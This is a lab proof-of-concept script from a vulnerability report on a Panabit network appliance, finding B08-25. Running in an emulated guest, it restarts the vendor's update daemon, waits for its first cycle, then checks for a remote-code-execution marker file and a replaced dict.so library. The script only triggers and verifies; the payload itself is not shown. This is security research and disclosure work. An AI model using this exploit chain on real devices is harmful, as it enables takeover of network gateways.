# B08-25 PoC B4 - lab command executed inside the emulated Panabit guest.
# The vendor daemon is restarted the way the web UI does it (ajax_sys_news:83) and then left alone:
# its first cycle runs 120 s after start (system_news_check:332-358). No manual call of get_dpi_news.
. /etc/PG.conf
echo "=== [B4] daemon restarted through the vendor appctrl; auto-upgrade switch is OFF ==="
rm -f /tmp/poc_cloud_info_rce.txt
/usr/ramdisk/app/webui/appctrl start sys_new_check >/dev/null 2>&1 &
sleep 3
date '+%T'; ps -eo pid,ppid,user,args | grep '[s]ystem_news_check' || echo "(not running)"
echo "[switch state]"; cat ${PGETC}/web/system_dpi_check.conf
echo "[dict.so before: vendor md5 2120e5c8a14344aa5a4f82533d9105e3]"; md5sum /usr/panabit/bin/dict.so /usr/ramdisk/bin/dict.so
echo "[waiting 140 s - nothing else is done]"; sleep 140
date '+%T'
echo "[daemon after its first cycle]"; ps -eo pid,ppid,user,args | grep '[s]ystem_news_check' || echo "(not running)"
echo "[marker: payload executed inside the vendor daemon]"; cat /tmp/poc_cloud_info_rce.txt 2>&1
echo "[system_dpi.info written by the vendor daemon]"; cat /usr/ramdisk/tmp/sys_new/system_dpi.info 2>&1
echo "[after ipe_monitor 'upgrade_sigdb']"; cat /usr/ramdisk/tmp/dpiupresult 2>&1
md5sum /usr/panabit/bin/dict.so /usr/ramdisk/bin/dict.so; ls -la /usr/panabit/bin/dict.so
grep -a 'B08-25 POC' /usr/panabit/bin/dict.so || echo "(marker not found)"
echo "[engine]"; /usr/ramdisk/bin/floweye config stat 2>&1 | grep '^cfgload='
